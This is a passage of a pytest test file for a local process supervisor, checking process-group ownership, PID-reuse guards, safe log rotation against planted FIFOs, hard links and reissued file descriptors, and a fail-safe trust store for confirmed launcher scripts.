    was signalled, so the project must still be managed afterwards."""
    from lwsm.supervisor import SupervisorError

    write_launcher(project, "sleep 30\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)

    try:
        with monkeypatch.context() as patched:
            patched.setattr(os, "getpgrp", lambda: managed.pid)
            with pytest.raises(SupervisorError, match="our own"):
                supervisor.stop(project, grace=0.5)
        assert project.resolve() in supervisor.running(), "the child was forgotten"
        os.fstat(managed.log_fd)  # raises if the descriptor was closed
    finally:
        supervisor.stop(project, grace=0.5)


def test_a_write_that_takes_nothing_refuses_rotation_and_keeps_the_log(
    supervisor, project, monkeypatch
) -> None:
    """The retry loop above must not spin the poll thread on a write that
    makes no progress: it refuses, and the original log is left whole."""
    managed = _rotatable(supervisor, project)
    size = os.fstat(managed.log_fd).st_size

    try:
        with monkeypatch.context() as patched:
            patched.setattr(os, "write", lambda fd, data: 0)
            with pytest.raises(OSError, match="no progress"):
                supervisor.rotate_if_needed(project)
    finally:
        assert os.fstat(managed.log_fd).st_size == size, "the log was emptied"
        supervisor.stop(project, grace=0.5)


def test_a_fifo_planted_where_the_rotated_log_goes_is_replaced_not_opened(
    supervisor, project
) -> None:
    """Opening a FIFO for writing blocks until a reader appears -- forever, on
    the thread that asked, with no error and no log line (LWSM-1229).

    LWSM-1229 refused the FIFO. Since LWSM-1401 the backup is never opened at
    all: the copy is written to a fresh private file and renamed over it, so a
    FIFO there is unlinked and the rotation completes.

    If this test ever hangs rather than fails, that IS the defect: something
    opened the backup's name again.
    """
    managed = _rotatable(supervisor, project)
    backup = managed.log_path.with_name(managed.log_path.name + ROTATION_SUFFIX)
    os.mkfifo(backup, 0o600)

    try:
        assert supervisor.rotate_if_needed(project) is True
        assert stat.S_ISREG(os.lstat(backup).st_mode), "the FIFO is still there"
    finally:
        supervisor.stop(project, grace=0.5)


def test_a_hard_link_at_the_rotated_path_is_never_emptied(supervisor, project) -> None:
    """A file the user cares about, hard-linked at the backup's name, must
    come through a rotation intact.

    LWSM-1229 refused it after checking, which only worked because emptying
    came after the check. Since LWSM-1401 nothing is emptied in place: the
    copy is renamed over the name, which unlinks that one name and leaves the
    user's file and its contents alone.

    Dies on writing the backup through its existing name.
    """
    managed = _rotatable(supervisor, project)
    backup = managed.log_path.with_name(managed.log_path.name + ROTATION_SUFFIX)
    bystander = project / "something-the-user-wanted"
    bystander.write_bytes(b"not ours to destroy")
    os.link(bystander, backup)

    try:
        assert supervisor.rotate_if_needed(project) is True
        assert bystander.read_bytes() == b"not ours to destroy", (
            "the hard-linked file was written through"
        )
    finally:
        supervisor.stop(project, grace=0.5)


# --- LWSM-1167: owns_pid — is this pid in our child's process group? ----------


def test_owns_pid_accepts_our_child_and_refuses_a_stranger(
    supervisor: Supervisor, project: Path
) -> None:
    """The question `RowView.managed` should have been asking all along.

    This test process stands in for the stranger: a real, live pid in a
    different process group. That is exactly the case the old
    `set(running())` test called managed, because it never asked who was
    listening -- only whether we held an entry.
    """
    write_launcher(project, "sleep 30 &\ntouch ready\nwait\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    await_ready(project)

    assert supervisor.owns_pid(project, managed.pid)
    assert not supervisor.owns_pid(project, os.getpid()), (
        "the test process is alive and in another group -- not ours"
    )
    assert not supervisor.owns_pid(Path("/srv/never-started"), managed.pid), (
        "a project we hold no child for owns nothing"
    )


def test_owns_pid_accepts_a_grandchild_in_the_group(
    supervisor: Supervisor, project: Path
) -> None:
    """The whole reason this is the GROUP and not the child's pid.

    A launcher that spawns the real server leaves the port held by a
    grandchild, and comparing against the child's own pid would report every
    wrapper-script project as not ours -- the shape LWSM-1009's acceptance
    names and LWSM-1132 shipped a bug behind. `start_new_session=True` is what
    makes the group answer available at all.
    """
    write_launcher(project, "sleep 30 &\ntouch ready\nwait\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    await_ready(project)

    grandchildren = psutil.Process(managed.pid).children(recursive=True)
    assert grandchildren, "precondition: the launcher must have spawned one"

    assert supervisor.owns_pid(project, grandchildren[0].pid), (
        "the grandchild holds the port in real launchers, and it is in the group"
    )


def test_owns_pid_refuses_everything_once_the_child_is_gone(
    supervisor: Supervisor, project: Path, monkeypatch
) -> None:
    """The PID-reuse guard, which is why this cannot be a bare getpgid compare.

    Once our child is gone its pid is free to be reallocated as some unrelated
    process's group id. `is_running()` on the handle captured at spawn is what
    tells them apart -- ADR-0004's "the recorded child PID **plus its
    create_time**". A reused PID cannot be had on demand, so the handle is made to
    say so while a live process sits in the group: the `getpgid` compare alone
    would call that one ours. After a stop the entry itself is gone.
    """
    write_launcher(project, "sleep 30 &\ntouch ready\nwait\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    await_ready(project)
    server = child_running(managed.pid, "sleep", "30")
    assert supervisor.owns_pid(project, managed.pid), "precondition"
    assert supervisor.owns_pid(project, server.pid), "precondition"

    with monkeypatch.context() as reused:
        gone = SimpleNamespace(pid=managed.pid, is_running=lambda: False)
        reused.setattr(managed, "handle", gone)
        assert not supervisor.owns_pid(project, server.pid)

    supervisor.stop(project, grace=0.5)

    assert not supervisor.owns_pid(project, managed.pid)


def test_owns_pid_refuses_a_child_that_has_already_exited(
    supervisor: Supervisor, project: Path
) -> None:
    """The `_alive` PID-reuse guard, which the stop-path test cannot reach.

    `stop()` POPS the registry entry (LWSM-1138), so after a stop `owns_pid`
    answers False from its `managed is None` branch and never consults the
    guard at all. The mutation run proved it: deleting `_alive` left that test
    green, which read as "the guard is untested" and was exactly right.

    A launcher that exits on its own leaves the entry in place -- LWSM-1165
    keeps it while the group lives, and nothing reaps here because that is the
    controller's poll. The child is then an unreaped zombie whose pid is STILL
    RESERVED, so `getpgid` happily answers and returns the child's own pid as
    its group. Only `_alive` separates "our child holds this port" from "our
    child is dead and its pid is on borrowed time".
    """
    write_launcher(project, "exit 0\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)

    proc = psutil.Process(managed.pid)
    deadline = time.monotonic() + 5
    while time.monotonic() < deadline and proc.status() != psutil.STATUS_ZOMBIE:
        time.sleep(0.02)
    assert proc.status() == psutil.STATUS_ZOMBIE, "precondition: exited, unreaped"
    assert Path(project).resolve() in supervisor.running(), (
        "precondition: the entry must still be held, or this test measures the "
        "`managed is None` branch instead of the guard -- which is how the "
        "first version of it passed against code with no guard at all"
    )
    assert os.getpgid(managed.pid) == managed.pid, (
        "precondition: the zombie's pid is still reserved and still its own pgid"
    )

    assert not supervisor.owns_pid(project, managed.pid)


def test_owns_pid_accepts_the_server_a_wrapper_left_behind(
    supervisor: Supervisor, project: Path
) -> None:
    """review-code 2026-10-01 L3-H1: the wrapper case `owns_pid`'s own
    docstring names. A `start.sh` that backgrounds the server and exits stays
    an unreaped zombie while its group lives, and `_alive` counts a zombie as
    dead — so the server it left was reported as a stranger's, and Stop and
    Open put the foreign-server disclosure in front of our own project.

    The zombie's pid cannot be reused while it is unreaped, so the PID-reuse
    guard is not what is at stake here; the test above still holds that.
    """
    write_launcher(project, "sleep 30 &\ntouch ready\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    await_ready(project)
    launcher = psutil.Process(managed.pid)
    deadline = time.monotonic() + 5
    while time.monotonic() < deadline and launcher.status() != psutil.STATUS_ZOMBIE:
        time.sleep(0.02)
    assert launcher.status() == psutil.STATUS_ZOMBIE, "precondition: launcher exited"
    server = [
        proc
        for proc in psutil.process_iter(["name"])
        if proc.info["name"] == "sleep" and _pgid(proc.pid) == managed.pid
    ]
    assert server, "precondition: the server it backgrounded is still running"

    assert supervisor.owns_pid(project, server[0].pid), (
        "the server a wrapper left running was reported as not ours"
    )


def test_a_wrapper_whose_server_lives_on_has_a_live_group(
    supervisor: Supervisor, project: Path
) -> None:
    """LWSM-1389: `exited()` answers for the launcher, so a wrapper that forks
    its server and exits reads as exited while the server is still binding.
    `group_alive` answers for the group, which is ADR-0004's "own child"."""
    write_launcher(project, "sleep 30 &\ntouch ready\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    await_ready(project)
    launcher = psutil.Process(managed.pid)
    deadline = time.monotonic() + 5
    while time.monotonic() < deadline and launcher.status() != psutil.STATUS_ZOMBIE:
        time.sleep(0.02)
    assert supervisor.exited(project), "precondition: the launcher exited"

    assert supervisor.group_alive(project)

    supervisor.stop(project, grace=0.5)
    assert not supervisor.group_alive(project), "stopped, so nothing is ours"


def test_a_project_that_respawns_itself_detached_leaves_our_group(
    supervisor: Supervisor, project: Path
) -> None:
    """LWSM-1054: project-e's Restart spawns a fresh copy in a NEW session and
    exits 0. Our group is then gone, so the entry is reaped, while a process
    outside any group we created holds the port. The controller reads that as
    `running (foreign)` (the state-table case of the same name); this is the
    operating-system half, with real processes (testing-overrides § T2)."""
    port = free_port()
    child = project / "copy.py"
    child.write_text(
        textwrap.dedent(f"""
            import os, socket, time
            sock = socket.socket()
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.bind(("127.0.0.1", {port}))
            sock.listen(1)
            with open("copy.pid", "w") as out:
                out.write(str(os.getpid()))
            while True:
                time.sleep(0.05)
        """),
        encoding="utf-8",
    )
    write_launcher(
        project,
        f"setsid {sys.executable} {child} > /dev/null 2>&1 < /dev/null &\n"
        "while [ ! -s copy.pid ]; do sleep 0.02; done\n"
        "touch ready\n"
        "exit 0\n",
    )
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    try:
        await_ready(project)
        copy_pid = int((project / "copy.pid").read_text(encoding="utf-8"))
        assert wait_until(lambda: supervisor.exited(project)), "launcher never exited"

        assert wait_until(lambda: project in (supervisor.reap_exited() or {})), (
            "our group is gone, so the entry must be reaped"
        )
        assert _pgid(copy_pid) not in (None, managed.pid), "the copy left our group"
        assert PortProbe().snapshot().holder(port) == copy_pid
    finally:
        # Read again: the copy may be up where `await_ready` gave up on it.
        with contextlib.suppress(OSError, ValueError):
            left = int((project / "copy.pid").read_text(encoding="utf-8"))
            if Path(f"/proc/{left}/cwd").resolve() == project:
                os.kill(left, signal.SIGTERM)
                wait_until(lambda: _gone(left))


def _gone(pid: int) -> bool:
    try:
        return psutil.Process(pid).status() == psutil.STATUS_ZOMBIE
    except psutil.NoSuchProcess:
        return True


# --- LWSM-1169: rotation works through a descriptor nothing else can close ----


def test_rotation_does_not_truncate_a_file_a_concurrent_stop_freed_the_fd_for(
    supervisor: Supervisor, project: Path, tmp_path: Path, monkeypatch
) -> None:
    """A stop landing mid-rotation must not turn the truncate onto another file.

    `rotate_if_needed` reads the registry under the lock and then does its
    `fstat`, `pread` and `ftruncate` with the lock released -- on the poll
    thread, once a tick -- while `stop()` runs `_reap` on a worker and closes
    that same descriptor. Once the number is free the kernel reissues it to the
    next `open`, and the `ftruncate` blanks whatever now holds it: another
    project's log, the `.1` backup, or an atomic-write temp file.

    The interleaving is forced, not raced. A real `stop()` runs from inside the
    first `pread` and the bystander is opened straight after, so it provably
    takes the freed number -- which the assertion checks, because a test that
    failed to reissue the descriptor would pass while proving nothing. Two
    back-to-back calls would simply run in order.

    Dies on rotating through `managed.log_fd` instead of a duplicate.
    """
    sentinel = b"another project's log\n" * 64
    bystander = tmp_path / "bystander.log"
    bystander.write_bytes(sentinel)

    write_launcher(project, "sleep 30 &\ntouch ready\nwait\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    await_ready(project)

    lowered = 4096
    supervisor.max_log_bytes = lowered
    os.pwrite(managed.log_fd, b"x" * (lowered + 1), 0)

    real_pread = os.pread
    fired: list[int] = []

    def pread_inside_the_window(fd: int, length: int, offset: int) -> bytes:
        if not fired:
            fired.append(fd)
            # The real stop, on this thread: it pops the entry, signals the
            # group and reaps, and `_reap` closes `managed.log_fd`.
            supervisor.stop(project, grace=0.5)
            fired.append(os.open(bystander, os.O_RDWR))
        return real_pread(fd, length, offset)

    monkeypatch.setattr(os, "pread", pread_inside_the_window)
    try:
        supervisor.rotate_if_needed(project)
    finally:
        monkeypatch.setattr(os, "pread", real_pread)
        for stolen in fired[1:]:
            os.close(stolen)

    assert fired, "the window never opened, so this test proved nothing"
    assert fired[1] == managed.log_fd, (
        "the freed descriptor was not reissued to the bystander, so the hazard "
        "was not reproduced"
    )
    assert bystander.read_bytes() == sentinel, (
        "the rotation truncated a file that was not the log"
    )
    rotated = managed.log_path.with_name(managed.log_path.name + ".1")
    assert sentinel not in rotated.read_bytes(), (
        "the rotation copied a file that was not the log into the backup"
    )


def test_the_duplicate_is_taken_while_the_lock_still_proves_the_entry_is_held(
    supervisor: Supervisor, project: Path, monkeypatch
) -> None:
    """Looking the entry up and duplicating its descriptor is one step.

    Its sibling above covers the copy; this covers the gap before it. Taking
    the `ManagedProcess` under the lock and duplicating outside it leaves the
    same check-then-act: a `stop()` in between closes `managed.log_fd`, the
    next `open` takes the freed number, and the `dup` then names that file --
    so the whole rotation runs against a bystander rather than merely ending
    on one.

    The lock is asked about at the `dup` itself. A stop run in that gap shows
    the same only where it finishes in time, which a loaded machine's may not.

    Dies on widening the lock to the lookup alone.
    """
    write_launcher(project, "sleep 30 &\ntouch ready\nwait\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    await_ready(project)

    lowered = 4096
    supervisor.max_log_bytes = lowered
    os.pwrite(managed.log_fd, b"x" * (lowered + 1), 0)

    lock = supervisor._registry.lock
    real_dup = os.dup
    held: list[bool] = []

    def dup(fd: int) -> int:
        if fd == managed.log_fd:
            held.append(not lock.acquire(blocking=False))
            if not held[-1]:
                lock.release()
        return real_dup(fd)

    with monkeypatch.context() as watched:
        watched.setattr(os, "dup", dup)
        rotated = supervisor.rotate_if_needed(project)

    assert held == [True], "the descriptor was copied with the lock let go"
    assert rotated, "the log over the cap was not rotated at all"


# --------------------------------------------------------------------------
# LWSM-1046 — a confirmation lasts across restarts, not just the session
# --------------------------------------------------------------------------

FINGERPRINT = "a" * 64
OTHER_FINGERPRINT = "b" * 64


def test_a_confirmation_survives_a_restart(project: Path, tmp_path: Path) -> None:
    """ADR-0003's gate is "one-time per-project": asked once, not once a session.

    Re-asking every launch trains the user to click through the one dialog
    that exists to make them read what will run.
    """
    path = tmp_path / "config" / "trust.json"
    TrustStore(path).confirm(project, FINGERPRINT)

    reopened = TrustStore(path)
    assert reopened.is_confirmed(project, FINGERPRINT)
    assert not reopened.is_confirmed(project, OTHER_FINGERPRINT)


def test_a_revocation_survives_a_restart(project: Path, tmp_path: Path) -> None:
    path = tmp_path / "trust.json"
    store = TrustStore(path)
    store.confirm(project, FINGERPRINT)
    store.revoke(project)

    assert not TrustStore(path).is_confirmed(project, FINGERPRINT)


@pytest.mark.skipif(os.geteuid() == 0, reason="root writes in a mode-0500 folder")
def test_a_revocation_that_was_not_saved_says_so(project: Path, tmp_path: Path) -> None:
    """LWSM-1474: a failed save only logged "not saved", so the window promised
    the next start would ask while `trust.json` still held the confirmation —
    and after a restart Start ran the launcher with no prompt. `revoke` now
    returns the failure for the window to show; a saved one returns None."""
    folder = tmp_path / "config"
    path = folder / "trust.json"
    store = TrustStore(path)
    store.confirm(project, FINGERPRINT)
    assert store.revoke(project) is None
    store.confirm(project, FINGERPRINT)
    folder.chmod(0o500)
    try:
        reason = store.revoke(project)
    finally:
        folder.chmod(0o700)

    assert reason is not None and "Permission denied" in reason, reason
    assert TrustStore(path).is_confirmed(project, FINGERPRINT), (
        "precondition: the file still holds the confirmation"
    )


def test_the_trust_file_is_private(project: Path, tmp_path: Path) -> None:
    """It says which launchers may run unasked, so no one else may read it."""
    path = tmp_path / "trust.json"
    TrustStore(path).confirm(project, FINGERPRINT)

    assert stat.S_IMODE(path.stat().st_mode) == 0o600


def test_an_unreadable_trust_file_trusts_nothing_and_says_why(
    project: Path, tmp_path: Path
) -> None:
    """Losing the file only means asking again, which is the safe direction."""
    path = tmp_path / "trust.json"
    path.write_text("{not json", encoding="utf-8")

    store = TrustStore(path)
    assert not store.is_confirmed(project, FINGERPRINT)
    assert store.reasons

    # And the next confirmation replaces it rather than failing on it.
    store.confirm(project, FINGERPRINT)
    assert TrustStore(path).is_confirmed(project, FINGERPRINT)


def test_a_trust_file_holding_nan_is_refused_like_the_other_two(
    project: Path, tmp_path: Path
) -> None:
    """LWSM-1357. `NaN` is Python's, not JSON's, and the registry and the
    settings file refused it while this reader took it. Refused here too,
    which trusts nothing: the safe direction, as for any unreadable file."""
    path = tmp_path / "trust.json"
    path.write_text(
        f'{{"schema_version": 1, "confirmed": {{"{project.resolve()}": '
        f'"{FINGERPRINT}"}}, "note": NaN}}',
        encoding="utf-8",
    )

    store = TrustStore(path)
    assert not store.is_confirmed(project, FINGERPRINT)
    assert store.reasons == [f"{quoted(str(path))}: not valid JSON (ValueError)"]


def test_a_trust_file_that_repeats_a_key_trusts_nothing_and_says_why(
    project: Path, tmp_path: Path
) -> None:
    """LWSM-1436: the reader kept the last of two fingerprints for one project
    and said nothing, so a hand edit decided which launcher ran unasked.
    Neither is trusted, the store's rule for anything it cannot read."""
    path = tmp_path / "trust.json"
    key = json.dumps(str(project.resolve()))
    path.write_text(
        f'{{"schema_version": 1, "confirmed": {{{key}: "{"0" * 64}", '
        f'{key}: "{FINGERPRINT}"}}}}',
        encoding="utf-8",
    )

    store = TrustStore(path)

    assert not store.is_confirmed(project, FINGERPRINT)
    assert store.reasons == [
        f"{quoted(str(path))}: repeats the key {quoted(str(project.resolve()))}; "
        "trusting nothing in it"
    ]


def test_a_trust_file_that_is_not_an_object_says_so(
    project: Path, tmp_path: Path
) -> None:
    """LWSM-1357 moved the reading to `load_json_object`; this file keeps its
    own words for each refusal, and this one was pinned by nothing."""
    path = tmp_path / "trust.json"
    path.write_text("[]", encoding="utf-8")

    assert TrustStore(path).reasons == [f"{quoted(str(path))}: not a JSON object"]


def test_a_malformed_entry_is_dropped_and_the_rest_kept(
    project: Path, tmp_path: Path
) -> None:
    good = project.resolve()
    path = tmp_path / "trust.json"
    path.write_text(
        json.dumps(
            {
                "schema_version": 1,
                "confirmed": {
                    str(good): FINGERPRINT,
                    "relative/path": FINGERPRINT,
                    str(tmp_path / "other"): "not-a-digest",
                    str(tmp_path / "third"): 7,
                },
            }
        ),
        encoding="utf-8",
    )

    store = TrustStore(path)
    assert store.is_confirmed(project, FINGERPRINT)
    assert not store.is_confirmed(tmp_path / "other", "not-a-digest")
    assert len(store.reasons) == 3


def test_a_newer_schema_is_not_read_as_this_one(project: Path, tmp_path: Path) -> None:
    path = tmp_path / "trust.json"
    path.write_text(
        json.dumps(
            {"schema_version": 2, "confirmed": {str(project.resolve()): FINGERPRINT}}
        ),
        encoding="utf-8",
    )

    store = TrustStore(path)
    assert not store.is_confirmed(project, FINGERPRINT)
    assert store.reasons


def test_a_confirmation_that_cannot_be_saved_still_holds_this_session(
    project: Path, tmp_path: Path
) -> None:
    """A symlink planted at the path is refused, and the click is not lost."""
    target = tmp_path / "elsewhere.json"
    path = tmp_path / "trust.json"
    path.symlink_to(target)

    store = TrustStore(path)
    store.confirm(project, FINGERPRINT)

    assert store.is_confirmed(project, FINGERPRINT)
    assert not target.exists()
    assert store.reasons


def _written_but_not_durable(monkeypatch) -> None:
    """`write_atomically` that writes, then reports the directory fsync failed."""
    real = stores_module.write_atomically

    def not_durable(path, data, **kwargs):
        real(path, data, **kwargs)
        raise ConfigFileNotDurable(f"{path}: written, but not made durable")

    monkeypatch.setattr(stores_module, "write_atomically", not_durable)


def test_a_trust_file_written_but_not_durable_is_not_called_unsaved(
    project: Path, tmp_path: Path, monkeypatch, caplog
) -> None:
    """LWSM-1415. "Not saved, so this lasts until the app closes" was untrue:
    the file was written, and a reopened store reads the confirmation back."""
    path = tmp_path / "trust.json"
    store = TrustStore(path)
    _written_but_not_durable(monkeypatch)

    with caplog.at_level("WARNING"):
        store.confirm(project, FINGERPRINT)

    assert store.reasons == []
    assert TrustStore(path).is_confirmed(project, FINGERPRINT)
    assert "not made durable" in caplog.text
    assert "not saved" not in caplog.text


def test_a_started_record_written_but_not_durable_is_not_called_unsaved(
    tmp_path: Path, monkeypatch, caplog
) -> None:
    """LWSM-1415's sweep: `StartedStore` has the same write and the same catch."""
    path = tmp_path / "started.json"
    store = StartedStore(path)
    _written_but_not_durable(monkeypatch)

    with caplog.at_level("WARNING"):
        store.add(StartedEntry(tmp_path / "a", "a", 4242, 1.5, 3000))

    assert "not made durable" in caplog.text
    assert "not saved" not in caplog.text
    assert [entry.pid for entry in StartedStore(path).entries()] == [4242]


def test_a_store_with_no_path_writes_nothing(project: Path) -> None:
    """The default every test's `Supervisor` gets: memory only."""
    TrustStore().confirm(project, FINGERPRINT)
    assert not stores_module.default_trust_path().exists()


def test_a_stop_that_fails_with_any_error_before_signalling_keeps_the_project(
    supervisor, project, monkeypatch
) -> None:
    """review-code 2026-10-01 L3-L2: only `SupervisorError` put the popped
    entry back. An `OSError` from enumerating the group — `psutil` reading
    /proc — lost the child and leaked its log descriptor, and the project
    could then be started a second time."""
    write_launcher(project, "sleep 30\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)

    def unreadable(_managed):
        raise OSError(errno.EACCES, "Permission denied")

    try:
        with monkeypatch.context() as patched:
            patched.setattr(supervisor, "_group_members", unreadable)
            with pytest.raises(OSError):
                supervisor.stop(project, grace=0.5)
        assert project.resolve() in supervisor.running(), "the child was forgotten"
        os.fstat(managed.log_fd)  # raises if the descriptor was closed
    finally:
        supervisor.stop(project, grace=0.5)


def test_a_pid_that_left_the_group_before_its_handle_was_built_is_not_signalled(
    supervisor, project, monkeypatch
) -> None:
    """LWSM-1439: the group walk asked `getpgid` of a bare PID and built the
    handle afterwards, so a PID reused between the two was signalled as a
    member. Simulated by a first answer that is stale: the PID was in our
    group when asked and is a stranger by the time the handle exists.

    Dies on dropping the second `getpgid` taken through the handle."""
    write_launcher(project, "sleep 30 &\ntouch ready\nwait\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    await_ready(project)
    stranger = subprocess.Popen(["sleep", "30"])  # in the test's own group
    real = os.getpgid
    stale = [stranger.pid]

    def first_answer_stale(pid: int) -> int:
        if pid in stale:
            stale.remove(pid)
            return managed.pid
        return real(pid)

    try:
        with monkeypatch.context() as patched:
            patched.setattr(supervisor_module.os, "getpgid", first_answer_stale)
            outcome = supervisor.stop(project, grace=0.5)

        assert stranger.pid not in outcome.terminated
        assert stranger.poll() is None, "a process outside the group was signalled"
    finally:
        stranger.kill()
        stranger.wait()


def test_a_stop_that_fails_before_signalling_keeps_the_started_record(
    tmp_path: Path, project: Path, monkeypatch
) -> None:
    """LWSM-1438: the entry went back into `processes` but its `started.json`
    record had already been removed, so the next launch would show the live
    server as foreign. Dies on removing the record before the enumeration."""
    record = tmp_path / "started.json"
    sup = started_session(tmp_path, record)
    start_sleeper(sup, project)

    def unreadable(_managed):
        raise OSError(errno.EACCES, "Permission denied")

    try:
        with monkeypatch.context() as patched:
            patched.setattr(sup, "_group_members", unreadable)
            with pytest.raises(OSError):
                sup.stop(project, grace=0.5)

        assert project.resolve() in sup.running()
        assert [e["project"] for e in stored(record)] == [str(project.resolve())]
    finally:
        sup.stop(project, grace=0.5)
        sup.close()


def test_a_stop_that_fails_after_signalling_still_reaps_the_child(
    supervisor, project, monkeypatch
) -> None:
    """L01-L4, the other side of the test above: once SIGTERM has gone out the
    entry stays popped, so an error re-enumerating the group left the child
    unreaped and its log descriptor open, with nothing left that would ever
    release either. The reap now runs on the way out."""
    write_launcher(project, "sleep 30 &\ntouch ready\nwait\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    await_ready(project)  # or the stop races the fork and leaks the sleep
    real = supervisor._group_members
    calls: list[int] = []

    def fails_after_the_first_signal(target):
        calls.append(1)
        if len(calls) > 1:
            raise OSError(errno.EACCES, "Permission denied")
        return real(target)

    try:
        with monkeypatch.context() as patched:
            patched.setattr(supervisor, "_group_members", fails_after_the_first_signal)
            with pytest.raises(OSError):
                supervisor.stop(project, grace=0.5)
        assert managed.popen.returncode is not None, "the child was never reaped"
        with pytest.raises(OSError):
            os.fstat(managed.log_fd)  # the descriptor was released
    finally:
        supervisor.stop(project, grace=0.5)


def test_a_stop_that_fails_after_signalling_blocks_a_start_beside_survivors(
    supervisor, project, monkeypatch
) -> None:
    """LWSM-1441: when the re-enumeration after SIGTERM raised, the entry was
    already popped and nothing went into `stragglers`, so `start()` passed its
    pre-flight and spawned beside a group still running. Dies on dropping the
    straggler record from the failure path."""
    write_launcher(project, "trap '' TERM\nsleep 30 &\ntouch ready\nwait\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    await_ready(project)
    real = supervisor._group_members
    calls: list[int] = []

    def fails_after_the_first_signal(target):
        calls.append(1)
        if len(calls) > 1:
            raise OSError(errno.EACCES, "Permission denied")
        return real(target)

    try:
        with monkeypatch.context() as patched:
            patched.setattr(supervisor, "_group_members", fails_after_the_first_signal)
            with pytest.raises(OSError):
                supervisor.stop(project, grace=0.2)

        with pytest.raises(AlreadyRunning, match="survived the last stop"):
            supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    finally:
        _reap(managed.popen)
        supervisor.stop(project, grace=0.5)


def test_a_child_whose_handle_cannot_be_built_is_not_left_running(
    supervisor, project, monkeypatch
) -> None:
    """L3-L3: if `psutil.Process(popen.pid)` raised, `start()` closed the
    descriptor and re-raised while the child kept running, registered
    nowhere — a server nothing could stop."""
    write_launcher(project, "sleep 30\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    spawned: list[subprocess.Popen] = []
    real_popen = subprocess.Popen

    def recording_popen(*args, **kwargs):
        child = real_popen(*args, **kwargs)
        spawned.append(child)
        return child

    def no_handle(_pid):
        raise psutil.AccessDenied(_pid)

    with monkeypatch.context() as patched:
        patched.setattr(subprocess, "Popen", recording_popen)
        patched.setattr(psutil, "Process", no_handle)
        with pytest.raises(psutil.AccessDenied):
            supervisor.start(project, name="demo", argv=["./start.sh"], port=None)

    (child,) = spawned
    try:
        # Already collected when `start()` raised: nothing else will ever wait
        # on it, so "it exits eventually" would be a zombie at best.
        assert child.returncode is not None, "the child was left running"
    finally:
        if child.poll() is None:
            os.killpg(child.pid, signal.SIGKILL)
            child.wait()


def test_a_child_that_outlives_sigkill_does_not_hang_a_failed_start(
    supervisor, project, monkeypatch
) -> None:
    """LWSM-1524: the failure path waited on the killed child with no limit,
    so one stuck past SIGKILL (uninterruptible sleep) held `start()` for good.
    The wait is bounded and the child is reaped later by a daemon thread."""
    write_launcher(project, "sleep 30\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    real_popen = subprocess.Popen
    waits: list[float | None] = []
    spawned: list[subprocess.Popen] = []

    class Stuck(real_popen):
        def wait(self, timeout=None):
            waits.append(timeout)
            if len(waits) == 1:
                if timeout is None:
                    raise AssertionError("an unbounded wait would hang here")
                raise subprocess.TimeoutExpired(self.args, timeout)
            return super().wait(timeout)

    def spawn(*args, **kwargs):
        child = Stuck(*args, **kwargs)
        spawned.append(child)
        return child

    def no_handle(_pid):
        raise psutil.AccessDenied(_pid)

    with monkeypatch.context() as patched:
        patched.setattr(subprocess, "Popen", spawn)
        patched.setattr(psutil, "Process", no_handle)
        with pytest.raises(psutil.AccessDenied):
            supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    (child,) = spawned
    try:
        assert waits[0] == supervisor_module.KILL_TIMEOUT_SECONDS
        assert wait_until(lambda: child.returncode is not None), (
            "nothing reaped the child later"
        )
    finally:
        if child.poll() is None:
            os.killpg(child.pid, signal.SIGKILL)
            child.wait()


def test_the_log_of_a_server_this_session_did_not_start_is_still_capped(
    supervisor, project
) -> None:
    """review-code 2026-10-01 L3-M5: servers outlive the manager by design, and
    rotation ran only through the descriptor THIS session holds — so after a
    Quit, or for a server re-adopted after a relaunch, its log grew without
    the cap `design.md § Observability` promises. Rotated by path instead,
    with the same copy-then-truncate, which the child's `O_APPEND` keeps safe.
    """
    log_path = supervisor.log_path_for(project, "demo")
    log_path.parent.mkdir(parents=True, exist_ok=True)
    body = b"x" * (supervisor.max_log_bytes + 1)
    log_path.write_bytes(body)
    log_path.chmod(0o600)

    assert supervisor.rotate_log_at(project, "demo") is True
    assert log_path.stat().st_size == 0
    backup = log_path.with_name(log_path.name + ROTATION_SUFFIX)
    # The newest cap of bytes, which is all a rotation keeps (LWSM-1401).
    assert backup.read_bytes() == body[-supervisor.max_log_bytes :]
    assert supervisor.rotate_log_at(project, "demo") is False, "under the cap now"


def test_a_project_on_a_dead_mount_holds_up_neither_the_poll_nor_the_window(
    supervisor, dead_mount
